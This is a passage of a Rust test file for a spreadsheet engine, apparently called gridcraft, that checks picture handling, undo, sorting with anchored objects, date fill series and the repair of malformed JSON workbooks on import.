    assert!(s.doc().unwrap().wb.active().unwrap().preserved.as_ref().unwrap().elements.iter().any(|e| e.slot == "picture"));
    s.execute("pageLayout.background", json!({"base64": good})).unwrap();
    let els = &s.doc().unwrap().wb.active().unwrap().preserved.as_ref().unwrap().elements;
    assert!(!els.iter().any(|e| e.slot == "picture"), "retained background picture is retired: {els:?}");
    assert!(els.iter().any(|e| e.slot == "oleObjects"), "unrelated retained content stays");
    s.execute("edit.undo", json!({})).unwrap();
    assert!(
        s.doc().unwrap().wb.active().unwrap().preserved.as_ref().unwrap().elements.iter().any(|e| e.slot == "picture"),
        "undo restores the retained picture"
    );
}

/// Clear Background also retires an imported picture retained in passthrough, in one undoable edit.
#[test]
fn clearing_a_background_retires_a_retained_picture() {
    let mut s = s();
    let d = s.doc_mut().unwrap();
    let wb = std::sync::Arc::make_mut(&mut d.wb);
    let sh = std::sync::Arc::make_mut(&mut wb.sheets[0]);
    sh.preserved = Some(std::sync::Arc::new(gridcraft_model::Preserved {
        elements: vec![
            gridcraft_model::PreservedXml { slot: "picture".into(), xml: r#"<picture r:id="rId1"/>"#.into() },
            gridcraft_model::PreservedXml { slot: "oleObjects".into(), xml: "<oleObjects/>".into() },
        ],
        ..Default::default()
    }));
    s.execute("pageLayout.background", json!({"clear": true})).unwrap();
    let els = &s.doc().unwrap().wb.active().unwrap().preserved.as_ref().unwrap().elements;
    assert!(!els.iter().any(|e| e.slot == "picture"), "clear removes the retained picture: {els:?}");
    assert!(els.iter().any(|e| e.slot == "oleObjects"), "unrelated retained content stays");
    s.execute("edit.undo", json!({})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().preserved.as_ref().unwrap().elements.iter().any(|e| e.slot == "picture"));
}

/// A background picture the grid cannot decode is refused before it replaces the working one.
#[test]
fn an_unreadable_background_keeps_the_previous_one() {
    let mut s = s();
    let id = s.execute("pageLayout.background", json!({"base64": crate::io::base64_encode(&tiny_png())})).unwrap()["image"].as_u64();
    let r = s.execute("pageLayout.background", json!({"base64": crate::io::base64_encode(b"not a picture")}));
    assert!(r.is_err(), "{r:?}");
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert_eq!(sh.background.map(u64::from), id, "the working background stays");
    assert_eq!(sh.images.len(), 1);
}

/// Clearing a background removes only the picture the sheet names as its background: an ordinary
/// picture whose description happens to read "Sheet background" is untouched.
#[test]
fn clear_keeps_an_ordinary_picture_with_the_same_description() {
    let mut s = s();
    let png = crate::io::base64_encode(&tiny_png());
    s.execute("insert.picture", json!({"base64": png.clone(), "at": "C3", "alt": "Sheet background"})).unwrap();
    s.execute("pageLayout.background", json!({"base64": png})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    let background = sh.background.expect("the background is recorded");
    assert_eq!(sh.images.len(), 2);
    s.execute("pageLayout.background", json!({"clear": true})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert!(sh.background.is_none());
    assert_eq!(sh.images.len(), 1, "the ordinary picture stays");
    assert_ne!(sh.images[0].id, background);
}

/// A second picture replaces the sheet background instead of stacking on top of it, and the
/// sheet's ordinary pictures stay where they are.
#[test]
fn a_new_background_replaces_the_previous_one() {
    let mut s = s();
    s.execute("insert.picture", json!({"base64": crate::io::base64_encode(&tiny_png()), "at": "C3"})).unwrap();
    let png = crate::io::base64_encode(&tiny_png());
    let first =
        s.execute("pageLayout.background", json!({"base64": png.clone()})).unwrap()["image"].as_u64().expect("the first background is stored");
    let second = s.execute("pageLayout.background", json!({"base64": png})).unwrap()["image"].as_u64().expect("the second background is stored");
    assert_ne!(first, second);
    let sh = s.doc().unwrap().wb.active().unwrap();
    let backgrounds: Vec<u64> = sh.images.iter().filter(|i| i.alt == "Sheet background").map(|i| u64::from(i.id)).collect();
    assert_eq!(backgrounds, vec![second], "the new background is the one kept");
    assert_eq!(sh.background, Some(second as u32));
    assert_eq!(sh.images.iter().filter(|i| i.alt != "Sheet background").count(), 1, "floating pictures stay");
}

/// Every undo step holds a copy of the workbook. A picture's bytes and the VBA project are shared
/// between those copies instead of copied into each: a 20 MB picture used to cost another 20 MB
/// for every cell typed on its sheet, up to 100 steps (2 GB).
#[test]
fn undo_steps_share_picture_and_macro_bytes() {
    let mut s = s();
    s.execute("insert.picture", json!({"base64": crate::io::base64_encode(&tiny_png()), "at": "C3"})).unwrap();
    std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).vba_project = Some(b"vba".to_vec().into());
    for i in 1..=3 {
        s.execute("cell.set", json!({"cell": format!("A{i}"), "input": i.to_string()})).unwrap();
    }
    let d = s.doc().unwrap();
    let live = &d.wb.active().unwrap().images[0].data;
    let vba = d.wb.vba_project.as_ref().unwrap();
    assert_eq!(**live, tiny_png());
    assert!(d.undo.len() >= 3);
    for step in d.undo.iter().filter(|h| !h.wb.active().unwrap().images.is_empty()) {
        assert!(std::sync::Arc::ptr_eq(&step.wb.active().unwrap().images[0].data, live), "{}", step.label);
    }
    for step in d.undo.iter().rev().take(3) {
        assert!(std::sync::Arc::ptr_eq(step.wb.vba_project.as_ref().unwrap(), vba), "{}", step.label);
    }
    // Undo and redo still give the picture back as it was.
    s.execute("edit.undo", json!({"steps": 3})).unwrap();
    assert_eq!(*s.doc().unwrap().wb.active().unwrap().images[0].data, tiny_png());
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(*s.doc().unwrap().wb.active().unwrap().images[0].data, tiny_png());
}

/// Issue #5: images anchored in cells follow their row when the sheet is sorted.
#[test]
fn sort_moves_anchored_images_with_their_rows() {
    use gridcraft_model::AnchorMode;
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name", "Score"], ["b", 2], ["c", 3], ["a", 1]]})).unwrap();
    // One picture per data row, in its own row.
    let ib = add_image(&mut s, "A2", AnchorMode::MoveAndSize);
    let ic = add_image(&mut s, "A3", AnchorMode::MoveAndSize);
    let ia = add_image(&mut s, "A4", AnchorMode::MoveAndSize);
    s.execute("selection.set", json!({"range": "A1:B4"})).unwrap();
    s.execute("data.sortAscending", json!({"header": true, "column": "A"})).unwrap();
    // Ascending by name: b, c, a → a, b, c. Each picture lands in its row's new home.
    assert_eq!(image_cell(&s, ib), Some(CellRef::parse("A3").unwrap()));
    assert_eq!(image_cell(&s, ic), Some(CellRef::parse("A4").unwrap()));
    assert_eq!(image_cell(&s, ia), Some(CellRef::parse("A2").unwrap()));
}

/// An `absolute`-pinned object stays exactly where it was drawn across a sort and a row delete.
#[test]
fn absolute_objects_ignore_sort_and_structural_edits() {
    use gridcraft_model::AnchorMode;
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name", "Score"], ["b", 2], ["c", 3], ["a", 1]]})).unwrap();
    let pinned = add_image(&mut s, "A3", AnchorMode::Absolute);
    s.execute("selection.set", json!({"range": "A1:B4"})).unwrap();
    s.execute("data.sortAscending", json!({"header": true, "column": "A"})).unwrap();
    assert_eq!(image_cell(&s, pinned), Some(CellRef::parse("A3").unwrap()));
    s.execute("home.deleteRows", json!({"rows": "2:2"})).unwrap();
    assert_eq!(image_cell(&s, pinned), Some(CellRef::parse("A3").unwrap()));
}

/// Deleting a row removes the sparkline located on it; later ones shift up.
#[test]
fn deleting_a_row_removes_its_sparklines() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2, 3], [4, 5, 6], [7, 8, 9]]})).unwrap();
    s.execute("insert.sparkline", json!({"range": "A2:C2", "location": "E2"})).unwrap();
    s.execute("insert.sparkline", json!({"range": "A3:C3", "location": "E3"})).unwrap();
    s.execute("home.deleteRows", json!({"rows": "2:2"})).unwrap();
    let got: Vec<(String, String)> =
        s.doc().unwrap().wb.active().unwrap().sparklines.iter().map(|sp| (sp.cell.to_string(), sp.source.clone())).collect();
    assert_eq!(got, vec![("E2".to_string(), "A2:C2".to_string())]);
}

/// A "move but don't size" object follows its row across a sort but keeps its size.
#[test]
fn move_only_objects_follow_but_do_not_resize() {
    use gridcraft_model::AnchorMode;
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name", "N"], ["b", 2], ["a", 1]]})).unwrap();
    let id = add_image(&mut s, "A2", AnchorMode::MoveOnly);
    s.execute("selection.set", json!({"range": "A1:B3"})).unwrap();
    s.execute("data.sortAscending", json!({"column": "A"})).unwrap();
    // "a" moved to row 2 and "b" to row 3, so the image follows from A2 to A3.
    assert_eq!(image_cell(&s, id), Some(CellRef::parse("A3").unwrap()));
    let a = s.doc().unwrap().wb.active().unwrap().images.iter().find(|i| i.id == id).unwrap().anchor;
    assert_eq!((a.width, a.height), (40.0, 40.0));
}

/// `object.setAnchorMode` changes how an object follows its cells.
#[test]
fn set_anchor_mode_changes_following() {
    use gridcraft_model::AnchorMode;
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name", "N"], ["b", 2], ["a", 1]]})).unwrap();
    let id = add_image(&mut s, "A2", AnchorMode::MoveAndSize);
    let r = s.execute("object.setAnchorMode", json!({"kind": "image", "id": id, "mode": "dontMoveOrSizeWithCells"})).unwrap();
    assert_eq!(r["mode"], "absolute");
    s.execute("selection.set", json!({"range": "A1:B3"})).unwrap();
    s.execute("data.sortAscending", json!({"column": "A"})).unwrap();
    // Pinned absolute: it stays put even though its row moved.
    assert_eq!(image_cell(&s, id), Some(CellRef::parse("A2").unwrap()));
    // A bad mode is rejected, not silently ignored.
    assert!(s.execute("object.setAnchorMode", json!({"kind": "image", "id": id, "mode": "sideways"})).is_err());
}

/// A sort moves only objects anchored inside the sorted block on both axes: a picture beside
/// the block (same rows, other columns) stays where it is.
#[test]
fn sort_leaves_objects_outside_the_block_alone() {
    use gridcraft_model::AnchorMode;
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Name", "Score"], ["b", 2], ["c", 3], ["a", 1]]})).unwrap();
    let beside = add_image(&mut s, "Z3", AnchorMode::MoveAndSize);
    let inside = add_image(&mut s, "B3", AnchorMode::MoveAndSize);
    s.execute("selection.set", json!({"range": "A1:B4"})).unwrap();
    s.execute("data.sortAscending", json!({"header": true, "column": "A"})).unwrap();
    assert_eq!(image_cell(&s, beside), Some(CellRef::parse("Z3").unwrap()));
    // "c" moved from row 3 to row 4, taking the picture in B3 with it.
    assert_eq!(image_cell(&s, inside), Some(CellRef::parse("B4").unwrap()));
}

/// Inserted pictures default to Excel's "Move but don't size with cells".
#[test]
fn inserted_pictures_move_but_do_not_size() {
    let mut s = s();
    let b64 = crate::io::base64_encode(&tiny_png());
    let id = s.execute("insert.picture", json!({"base64": b64, "at": "C3"})).unwrap()["image"].as_u64().unwrap() as u32;
    let mode = |s: &Session| s.doc().unwrap().wb.active().unwrap().images.iter().find(|i| i.id == id).unwrap().anchor.mode;
    assert_eq!(mode(&s), gridcraft_model::AnchorMode::MoveOnly);
    let b64 = crate::io::base64_encode(&tiny_png());
    let id2 = s.execute("insert.picture", json!({"base64": b64, "mode": "absolute"})).unwrap()["image"].as_u64().unwrap() as u32;
    let m2 = s.doc().unwrap().wb.active().unwrap().images.iter().find(|i| i.id == id2).unwrap().anchor.mode;
    assert_eq!(m2, gridcraft_model::AnchorMode::Absolute);
}

/// `object.setAnchorMode` needs a real object kind.
#[test]
fn set_anchor_mode_rejects_unknown_kind() {
    use gridcraft_model::AnchorMode;
    let mut s = s();
    let id = add_image(&mut s, "A2", AnchorMode::MoveAndSize);
    for kind in [json!(""), json!("widget"), serde_json::Value::Null] {
        assert!(s.execute("object.setAnchorMode", json!({"kind": kind, "id": id, "mode": "absolute"})).is_err());
    }
    let mode = |s: &Session| s.doc().unwrap().wb.active().unwrap().images[0].anchor.mode;
    assert_eq!(mode(&s), AnchorMode::MoveAndSize);
    s.execute("object.setAnchorMode", json!({"kind": "image", "id": id, "mode": "moveOnly"})).unwrap();
    assert_eq!(mode(&s), AnchorMode::MoveOnly);
}

fn original_cell_picture() -> Vec<u8> {
    let image = image::RgbaImage::from_fn(4, 2, |x, _| if x < 2 { image::Rgba([240, 60, 40, 255]) } else { image::Rgba([20, 100, 240, 128]) });
    let mut png = Vec::new();
    image::DynamicImage::ImageRgba8(image).write_to(&mut std::io::Cursor::new(&mut png), image::ImageFormat::Png).unwrap();
    png
}

fn insert_cell_picture(s: &mut Session, at: &str, alt: &str) {
    s.execute("insert.picture", json!({"placement": "cell", "at": at, "base64": crate::io::base64_encode(&original_cell_picture()), "alt": alt}))
        .unwrap();
}

fn cell_picture(s: &Session, at: &str) -> Option<std::sync::Arc<gridcraft_model::CellPicture>> {
    s.doc().unwrap().wb.active().unwrap().cell_pictures.get(&CellRef::parse(at).unwrap()).cloned()
}

#[test]
fn cell_picture_insert_validates_content_preserves_style_and_replaces_with_undo() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "B2", "input": "old"})).unwrap();
    s.execute("home.bold", json!({"range": "B2"})).unwrap();
    for bytes in [b"not an image".as_slice(), b"GIF89a", &original_cell_picture()[..24]] {
        assert!(s.execute("insert.picture", json!({"placement": "cell", "at": "B2", "base64": crate::io::base64_encode(bytes)})).is_err());
        assert_eq!(v(&s, "B2"), Value::from("old"));
    }
    insert_cell_picture(&mut s, "B2", "Original picture");
    assert_eq!(v(&s, "B2"), Value::Error(gridcraft_core::CellError::Value));
    let state = s.execute("cell.get", json!({"cell": "B2"})).unwrap();
    assert_eq!(state["type"], "picture");
    assert_eq!(state["text"], "#VALUE!");
    assert_eq!(state["input"], "");
    assert_eq!(state["picture"]["alt"], "Original picture");
    assert!(state["picture"].get("data").is_none());
    assert_eq!(state["style"]["font"]["bold"], true);
    assert!(s.doc().unwrap().wb.active().unwrap().images.is_empty());
    s.execute("cell.set", json!({"cell": "B2", "input": "=2+3"})).unwrap();
    assert!(cell_picture(&s, "B2").is_none());
    assert_eq!(v(&s, "B2"), Value::Number(5.0));
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(cell_picture(&s, "B2").unwrap().alt, "Original picture");
    s.execute("range.setValues", json!({"range": "B2", "values": [[7]]})).unwrap();
    assert!(cell_picture(&s, "B2").is_none());
    let mut jpeg = Vec::new();
    image::DynamicImage::ImageRgb8(image::RgbImage::from_pixel(2, 1, image::Rgb([60, 80, 100])))
        .write_to(&mut std::io::Cursor::new(&mut jpeg), image::ImageFormat::Jpeg)
        .unwrap();
    s.execute("insert.picture", json!({"placement": "cell", "at": "D2", "base64": crate::io::base64_encode(&jpeg), "mime": "wrong/client-mime"}))
        .unwrap();
    assert_eq!(cell_picture(&s, "D2").unwrap().mime, "image/jpeg");
}

#[test]
fn cell_picture_clipboard_clear_and_structural_edits_keep_complete_payload() {
    let mut s = s();
    insert_cell_picture(&mut s, "B2", "moves with the row");
    let original = cell_picture(&s, "B2").unwrap();
    s.execute("edit.copy", json!({"range": "B2"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "values", "at": "D2"})).unwrap();
    assert!(std::sync::Arc::ptr_eq(&original, &cell_picture(&s, "D2").unwrap()));
    s.execute("home.bold", json!({"range": "C1"})).unwrap();
    s.execute("edit.copy", json!({"range": "C1"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "formats", "at": "D2"})).unwrap();
    assert_eq!(cell_picture(&s, "D2").unwrap().alt, original.alt);
    s.execute("edit.clearFormats", json!({"range": "D2"})).unwrap();
    assert!(cell_picture(&s, "D2").is_some());
    s.execute("edit.clearContents", json!({"range": "D2"})).unwrap();
    assert!(cell_picture(&s, "D2").is_none());
    s.execute("cell.set", json!({"cell": "C1", "input": "3"})).unwrap();
    s.execute("edit.copy", json!({"range": "B2"})).unwrap();
    s.execute("edit.pasteSpecial", json!({"what": "values", "at": "C1", "operation": "add"})).unwrap();
    assert!(cell_picture(&s, "C1").is_none());
    assert_eq!(v(&s, "C1"), Value::Error(gridcraft_core::CellError::Value));
    s.execute("home.insertRows", json!({"rows": "2:2"})).unwrap();
    s.execute("home.insertColumns", json!({"cols": "B:B"})).unwrap();
    assert_eq!(cell_picture(&s, "C3").unwrap().alt, original.alt);
    s.execute("edit.cut", json!({"range": "C3"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Destination"})).unwrap();
    s.execute("edit.paste", json!({"at": "E4"})).unwrap();
    assert_eq!(cell_picture(&s, "E4").unwrap().alt, original.alt);
    assert!(s.doc().unwrap().wb.sheet(0).unwrap().cell(CellRef::parse("C3").unwrap()).is_none());
    s.execute("home.deleteColumns", json!({"cols": "E:E"})).unwrap();
    assert!(cell_picture(&s, "E4").is_none());
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(cell_picture(&s, "E4").unwrap().data, original.data);
}

#[test]
fn cell_picture_follows_sort_filter_and_blocks_formula_spills() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Rank", "Picture"], [2], [1]]})).unwrap();
    insert_cell_picture(&mut s, "B2", "rank two");
    insert_cell_picture(&mut s, "B3", "rank one");
    s.execute("data.sort", json!({"range": "A1:B3", "header": true, "keys": [{"column": "A", "order": "asc"}]})).unwrap();
    assert_eq!(cell_picture(&s, "B2").unwrap().alt, "rank one");
    assert_eq!(cell_picture(&s, "B3").unwrap().alt, "rank two");
    s.execute("selection.set", json!({"range": "A1:B3"})).unwrap();
    s.execute("data.filter", json!({})).unwrap();
    s.execute("data.filterBy", json!({"column": "A", "values": ["1"]})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().is_row_hidden(2));
    assert!(cell_picture(&s, "B3").is_some());
    insert_cell_picture(&mut s, "D2", "spill obstruction");
    s.execute("cell.set", json!({"cell": "D1", "input": "=SEQUENCE(2)"})).unwrap();
    assert_eq!(v(&s, "D1"), Value::Error(gridcraft_core::CellError::Spill));
    s.execute("edit.clearContents", json!({"range": "D2"})).unwrap();
    assert_eq!(v(&s, "D1"), Value::Number(1.0));
    assert_eq!(v(&s, "D2"), Value::Number(2.0));
}

#[test]
fn cell_picture_json_save_retains_content_and_pdf_draws_without_error_text() {
    let mut s = s();
    insert_cell_picture(&mut s, "B2", "original pixels");
    let saved = s.execute("file.saveBytes", json!({"format": "json"})).unwrap();
    s.execute("file.open", json!({"name": "pictures.json", "base64": saved["base64"]})).unwrap();
    assert_eq!(cell_picture(&s, "B2").unwrap().data, original_cell_picture());
    let pdf = s.execute("file.exportPdf", json!({"range": "A1:C3"})).unwrap();
    let data = crate::io::base64_decode(pdf["base64"].as_str().unwrap()).unwrap();
    let pdf_text = String::from_utf8_lossy(&data);
    assert!(pdf_text.contains("/Subtype /Image"));
    assert!(!pdf_text.contains("(#VALUE!) Tj"));
    s.execute("home.hideRows", json!({"rows": "2:2"})).unwrap();
    let pdf = s.execute("file.exportPdf", json!({"range": "A1:C3"})).unwrap();
    let data = crate::io::base64_decode(pdf["base64"].as_str().unwrap()).unwrap();
    assert!(!String::from_utf8_lossy(&data).contains("/Subtype /Image"));
}

#[test]
fn cell_picture_side_map_follows_fill_shift_merge_and_undo() {
    let mut s = s();
    insert_cell_picture(&mut s, "B2", "shared pixels");
    let original = cell_picture(&s, "B2").unwrap();
    s.execute("edit.fillDown", json!({"range": "B2:B4"})).unwrap();
    for at in ["B2", "B3", "B4"] {
        assert!(std::sync::Arc::ptr_eq(&original, &cell_picture(&s, at).unwrap()));
    }
    s.execute("edit.autoFill", json!({"source": "A2", "target": "A2:B2", "mode": "formats"})).unwrap();
    assert!(cell_picture(&s, "B2").is_some());
    s.execute("edit.autoFill", json!({"source": "A3", "target": "A3:B3", "mode": "copy"})).unwrap();
    assert!(cell_picture(&s, "B3").is_none());
    s.execute("home.insertCells", json!({"range": "B2", "shift": "down"})).unwrap();
    assert!(cell_picture(&s, "B2").is_none());
    assert!(cell_picture(&s, "B3").is_some());
    assert!(cell_picture(&s, "B5").is_some());
    s.execute("home.deleteCells", json!({"range": "B3", "shift": "up"})).unwrap();
    assert!(cell_picture(&s, "B3").is_none());
    assert!(cell_picture(&s, "B4").is_some());
    s.execute("home.mergeCells", json!({"range": "A4:B4"})).unwrap();
    assert!(cell_picture(&s, "B4").is_none());
    s.execute("edit.undo", json!({})).unwrap();
    assert!(cell_picture(&s, "B4").is_some());
    s.execute("edit.clearAll", json!({"range": "A1:C5"})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().cell_pictures.is_empty());
    insert_cell_picture(&mut s, "XFD1048576", "grid edge");
    assert!(s.execute("home.insertRows", json!({"rows": "1048576:1048576"})).is_err());
    assert_eq!(cell_picture(&s, "XFD1048576").unwrap().alt, "grid edge");
}

#[test]
fn cell_picture_cut_uses_live_source_after_edit() {
    for clear in [false, true] {
        let mut s = s();
        insert_cell_picture(&mut s, "B2", "original");
        s.execute("edit.cut", json!({"range": "B2"})).unwrap();
        if clear {
            s.execute("edit.clearContents", json!({"range": "B2"})).unwrap();
        } else {
            insert_cell_picture(&mut s, "B2", "replacement");
        }
        s.execute("edit.paste", json!({"at": "D2"})).unwrap();
        assert!(cell_picture(&s, "B2").is_none());
        if clear {
            assert!(cell_picture(&s, "D2").is_none());
            assert_eq!(v(&s, "D2"), Value::Empty);
        } else {
            assert_eq!(cell_picture(&s, "D2").unwrap().alt, "replacement");
            assert_eq!(v(&s, "D2"), Value::Error(gridcraft_core::CellError::Value));
        }
    }
}

fn ymd(y: i64, m: i64, d: i64) -> Value {
    Value::Number(gridcraft_core::date::serial_from_ymd(gridcraft_core::DateSystem::D1900, y, m, d).unwrap())
}

fn series_date(seed: &str, range: &str, unit: &str) -> Session {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": seed})).unwrap();
    s.execute("edit.fillSeries", json!({"range": range, "direction": "columns", "type": "date", "dateUnit": unit})).unwrap();
    s
}

#[test]
fn fill_series_month_clamps_to_month_end() {
    let s = series_date("2026-01-31", "A1:A4", "month");
    assert_eq!(v(&s, "A1"), ymd(2026, 1, 31));
    assert_eq!(v(&s, "A2"), ymd(2026, 2, 28));
    assert_eq!(v(&s, "A3"), ymd(2026, 3, 31));
    assert_eq!(v(&s, "A4"), ymd(2026, 4, 30));
    // Mid-month seeds are untouched.
    let s = series_date("2026-01-15", "A1:A4", "month");
    assert_eq!(v(&s, "A4"), ymd(2026, 4, 15));
}

#[test]
fn fill_series_weekday_out_of_range_step_errors() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "45000"})).unwrap();
    let r = s.execute("edit.fillSeries", json!({"range": "A1:A2", "direction": "columns", "type": "date", "dateUnit": "weekday", "step": 1e12}));
    assert!(r.is_err());
    assert_eq!(v(&s, "A2"), Value::Empty);
}

/// A step of a million weekdays moves whole weeks at a time instead of visiting every day, and
/// lands where counting day by day would.
#[test]
fn fill_series_weekday_large_step_is_arithmetic() {
    let mut s = s();
    // 45005 is Monday 20 March 2023; five weekdays on from a Monday is the next Monday.
    s.execute("cell.set", json!({"cell": "A1", "input": "45005"})).unwrap();
    s.execute("edit.fillSeries", json!({"range": "A1:A3", "direction": "columns", "type": "date", "dateUnit": "weekday", "step": 1_000_000}))
        .unwrap();
    assert_eq!(v(&s, "A2"), Value::Number(45005.0 + 1_400_000.0));
    assert_eq!(v(&s, "A3"), Value::Number(45005.0 + 2_800_000.0));
    s.execute("cell.set", json!({"cell": "B1", "input": "45009"})).unwrap();
    s.execute("edit.fillSeries", json!({"range": "B1:B3", "direction": "columns", "type": "date", "dateUnit": "weekday", "step": -1})).unwrap();
    // Friday 24 March 2023 back one weekday at a time: Thursday, Wednesday.
    assert_eq!(v(&s, "B2"), Value::Number(45008.0));
    assert_eq!(v(&s, "B3"), Value::Number(45007.0));
}

#[test]
fn fill_series_month_leap_year() {
    let s = series_date("2028-01-31", "A1:A3", "month");
    assert_eq!(v(&s, "A2"), ymd(2028, 2, 29));
    assert_eq!(v(&s, "A3"), ymd(2028, 3, 31));
    let s = series_date("1996-01-31", "A1:A3", "month");
    assert_eq!(v(&s, "A2"), ymd(1996, 2, 29));
}

#[test]
fn fill_series_year_clamps_leap_day() {
    let s = series_date("2028-02-29", "A1:A5", "year");
    assert_eq!(v(&s, "A2"), ymd(2029, 2, 28));
    assert_eq!(v(&s, "A5"), ymd(2032, 2, 29));
}

#[test]
fn autofill_month_pattern_uses_workbook_date_system() {
    use std::sync::Arc;

    use gridcraft_core::date::serial_from_ymd;
    use gridcraft_core::{DateSystem, RangeRef};

    for sys in [DateSystem::D1900, DateSystem::D1904] {
        for (source, target, seeds, expected) in [
            ("A1:A2", "A1:A6", ["2026-01-31", "2026-03-31"], ["2026-01-31", "2026-03-31", "2026-05-31", "2026-07-31", "2026-09-30", "2026-11-30"]),
            ("A5:A6", "A1:A6", ["2026-09-30", "2026-11-30"], ["2026-01-30", "2026-03-30", "2026-05-30", "2026-07-30", "2026-09-30", "2026-11-30"]),
        ] {
            let mut s = s();
            Arc::make_mut(&mut s.doc_mut().unwrap().wb).date_system = sys;
            let start = RangeRef::parse(source).unwrap().start.a1();
            s.execute("range.setValues", json!({"range": start, "values": [[seeds[0]], [seeds[1]]]})).unwrap();
            s.execute("edit.autoFill", json!({"source": source, "target": target})).unwrap();
            for (row, date) in expected.iter().enumerate() {
                let parts: Vec<i64> = date.split('-').map(|p| p.parse().unwrap()).collect();
                let expected = Value::Number(serial_from_ymd(sys, parts[0], parts[1], parts[2]).unwrap());
                let cell = CellRef::new(row as u32, 0).a1();
                assert_eq!(v(&s, &cell), expected, "{sys:?} {source} -> {target}, {cell}: {date}");
            }
        }
    }
}

#[test]
fn autofill_month_pattern_clamps_to_month_end() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["2026-01-31"], ["2026-03-31"]]})).unwrap();
    s.execute("edit.autoFill", json!({"source": "A1:A2", "target": "A1:A6"})).unwrap();
    assert_eq!(v(&s, "A3"), ymd(2026, 5, 31));
    assert_eq!(v(&s, "A4"), ymd(2026, 7, 31));
    assert_eq!(v(&s, "A5"), ymd(2026, 9, 30));
    assert_eq!(v(&s, "A6"), ymd(2026, 11, 30));
}

#[test]
fn json_import_rebuilds_cell_store_bands_and_counts() {
    // #1008: the JSON reader trusted serialized band keys and the cached length. A file written
    // with a cell in the wrong band lost it from lookup, and a forged count underflowed on the
    // next removal.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A5", "input": "keep"})).unwrap();
    let wb = &s.doc().unwrap().wb;
    let mut v: serde_json::Value = serde_json::to_value(&**wb).unwrap();
    {
        let cells = v["sheets"][0]["cells"].as_object_mut().unwrap();
        let bands = cells["bands"].as_object_mut().unwrap();
        let band = bands.remove("0").expect("the cell is in band 0");
        let cell = band["rows"]["4"]["0"].clone();
        // Off-grid rows never belong in a sheet, whatever band holds them.
        bands.insert("1".into(), band);
        bands.insert("16384".into(), json!({"rows": {"1048576": {"0": cell}}}));
        cells.insert("len".into(), json!(0));
    }
    let bytes = serde_json::to_vec(&v).unwrap();
    let (back, warnings) = crate::io::open_bytes("book.json", &bytes).unwrap();
    let sh = back.active().unwrap();
    let cell = sh.cell(CellRef::parse("A5").unwrap());
    assert_eq!(cell.map(|c| c.value.clone()), Some(Value::text("keep")), "the cell is found where its row says");
    assert_eq!(sh.cells.len(), 1, "the count is rebuilt from the cells");
    assert!(warnings.iter().any(|w| w.contains("outside the 1,048,576")), "{warnings:?}");
    // Removal stays consistent: the forged count used to underflow.
    let mut cells = sh.cells.clone();
    cells.remove(CellRef::parse("A5").unwrap());
    assert_eq!(cells.len(), 0);
}

#[test]
fn json_import_orders_ranges_and_repairs_arrays() {
    // #2160: ranges and arrays were taken from a JSON workbook as written. A merge with its
    // corners swapped (or off the sheet) wrapped `height()` to about 4.29e9 in release, and an
    // array shorter than rows x cols was indexed past its end. Like Excel with a damaged file,
    // the open goes on: ranges are put in order on the sheet, damaged values are dropped.
    let mut s = s();
    s.execute("home.mergeCells", json!({"range": "B2:C3"})).unwrap();
    s.execute("cell.set", json!({"cell": "A5", "input": "keep"})).unwrap();
    s.execute("cell.set", json!({"cell": "B5", "input": "=LEN(A5)"})).unwrap();
    s.execute("cell.set", json!({"cell": "C5", "input": "7"})).unwrap();
    let wb = &s.doc().unwrap().wb;
    let good: serde_json::Value = serde_json::to_value(&**wb).unwrap();

    let mut file = good.clone();
    file["sheets"][0]["merges"][0] = json!({"start": {"row": 4_000_000_000u32, "col": 5}, "end": {"row": 2, "col": 1}});
    let (back, _) = crate::io::open_bytes("book.json", &serde_json::to_vec(&file).unwrap()).unwrap();
    let merge = back.active().unwrap().merges[0];
    assert_eq!(merge, gridcraft_core::RangeRef::parse("B3:F1048576").unwrap());
    assert_eq!(merge.height(), 1_048_574);

    // B5 (a formula) caches an array that claims a million values and holds none; C5 (a
    // constant) holds a well-formed array with a damaged one nested in it.
    let mut file = good;
    let band = file["sheets"][0]["cells"]["bands"].as_object_mut().unwrap().values_mut().next().unwrap();
    band["rows"]["4"]["1"]["value"] = json!({"t": "Array", "v": {"rows": 1000, "cols": 1000, "data": []}});
    let nested = json!({"t": "Array", "v": {"rows": 2, "cols": 2, "data": [{"t": "Number", "v": 1.0}]}});
    band["rows"]["4"]["2"]["value"] = json!({"t": "Array", "v": {"rows": 1, "cols": 2, "data": [{"t": "Number", "v": 1.0}, nested]}});
    let bytes = serde_json::to_vec(&file).unwrap();
    let (back, warnings) = crate::io::open_bytes("book.json", &bytes).unwrap();
    let sh = back.active().unwrap();
    let value = |a: &str| sh.cell(CellRef::parse(a).unwrap()).map(|c| c.value.clone());
    assert_eq!(value("B5"), Some(Value::Empty), "the damaged cached result is dropped");
    assert_eq!(value("C5"), Some(Value::Empty), "a damaged array nested in another is found");
    assert_eq!(value("A5"), Some(Value::text("keep")), "the rest of the sheet loads");
    assert!(sh.cell(CellRef::parse("B5").unwrap()).unwrap().formula.is_some(), "the formula stays");
    assert_eq!(
